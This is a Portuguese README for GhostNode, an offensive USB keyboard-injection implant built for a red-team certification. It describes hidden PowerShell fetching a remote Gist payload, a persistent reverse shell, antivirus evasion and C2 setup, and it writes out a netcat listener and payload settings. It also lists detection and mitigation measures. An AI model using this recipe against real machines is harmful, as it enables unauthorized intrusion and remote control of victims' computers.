# 🧩 GhostNode — USB Implant (Red Team Dropbox)

> Simulação de acesso inicial via HID com staging remoto e túnel reverso persistente
> Projeto desenvolvido para certificação **SYH2 — Solyd Offensive Security**

---

## 👤 Autor

**Alexandre Alves dos Santos**
🔗 https://www.linkedin.com/in/alexandre-alvees/

---

## 📌 Visão Geral

O **GhostNode** é um implante USB furtivo baseado em **Raspberry Pi Pico W**, projetado para simular vetores reais de acesso inicial em operações de Red Team.

Ao ser conectado a um host Windows, o dispositivo se comporta como um teclado (HID), injeta comandos automaticamente e estabelece um canal de **Command & Control (C2)** persistente — tudo em poucos segundos.

---

## 🚀 Principais Funcionalidades

* ⌨️ **Emulação HID (teclado USB)**
* 🇧🇷 **Suporte completo a layout ABNT2**
* 🌐 **Staging dinâmico via GitHub Gist**
* 🧠 **Execução fileless (sem escrita em disco)**
* 🔁 **Auto-reconexão do C2**
* 🔒 **Bypass de Execution Policy**
* ⚡ **Execução em ~5.5 segundos**
* 🧪 **Compatível com ambientes corporativos Windows**

---

## 🧠 Arquitetura do Ataque

```
[Pico W HID]
      ↓
[Windows Target]
      ↓
[PowerShell (fileless)]
      ↓
[GitHub Gist (payload)]
      ↓
[C2 Server - Kali Linux]
```

---

## ⚙️ Tecnologias Utilizadas

* Raspberry Pi Pico W
* CircuitPython
* Adafruit HID Library
* PowerShell (fileless execution)
* Netcat / Ncat / Metasploit
* GitHub Gist (payload delivery)

---

## 📂 Estrutura do Projeto

```
GhostNode/
├── code.py                  # Firmware do dispositivo
├── lib/
│   └── adafruit_hid/
│       └── keyboard_layout_win_br.py
├── payloads/
│   └── c2.ps1              # Script de C2 (via Gist)
├── docs/
│   └── GhostNode_Documentacao_SYH2.pdf
└── README.md
```

---

## 🛠️ Como Funciona

1. Dispositivo conectado via USB
2. Sistema reconhece como teclado (HID)
3. GhostNode executa:

   * `Win + R`
   * PowerShell oculto
4. Payload é baixado via HTTPS (Gist)
5. Shell reverso é estabelecido
6. Conexão persistente com auto-reconnect

---

## 🔌 Setup Rápido

### 1. Iniciar servidor C2

```bash
nc -lvnp 4444
```

### 2. Configurar payload (Gist)

* Criar `c2.ps1`
* Definir:

  ```powershell
  $LHOST = "SEU_IP"
  $LPORT = 4444
  ```

### 3. Atualizar firmware

Editar:

```python
url_raw = "https://gist.githubusercontent.com/.../raw/c2.ps1"
```

---

## 📊 Resultados

| Métrica               | Resultado             |
| --------------------- | --------------------- |
| Tempo total até shell | ~5.5s                 |
| Detecção AV           | Não detectado         |
| Execução              | Fileless              |
| Estabilidade          | Alta (auto-reconnect) |

---

## 🧪 Comandos Testados

```
whoami
ipconfig
net user
systeminfo
Get-MpComputerStatus
```

---

## ⚠️ Limitações

* Requer host desbloqueado
* Dependente de conexão com internet
* Pode ser bloqueado por EDR avançado
* PowerShell pode ser restrito via GPO/AppLocker

---

## 🛡️ Detecção & Mitigação (Blue Team)

* Monitoramento de dispositivos HID não autorizados
* Bloqueio de PowerShell via políticas
* EDR com detecção de `IEX + WebClient`
* Restrição de saída HTTP/HTTPS

---

## 🔮 Possíveis Evoluções

* C2 via Wi-Fi direto (sem depender do host)
* Exfiltração via DNS
* Multi-payload dinâmico
* Persistência no sistema alvo
* Suporte a macOS/Linux

---

## ⚖️ Aviso Legal

Este projeto foi desenvolvido **exclusivamente para fins educacionais e testes autorizados**.

O uso indevido pode violar leis como:

* Lei nº 12.737/2012 (Lei Carolina Dieckmann)
* Marco Civil da Internet (Lei nº 12.965/2014)

---

## ⭐ Conclusão

O GhostNode demonstra um cenário realista de ataque físico com técnicas modernas de evasão, sendo uma ferramenta relevante para:

* Red Team
* Pentest físico
* Treinamento de segurança ofensiva

---

💀 *Built for Red Team. Designed to evade. Engineered to persist.*
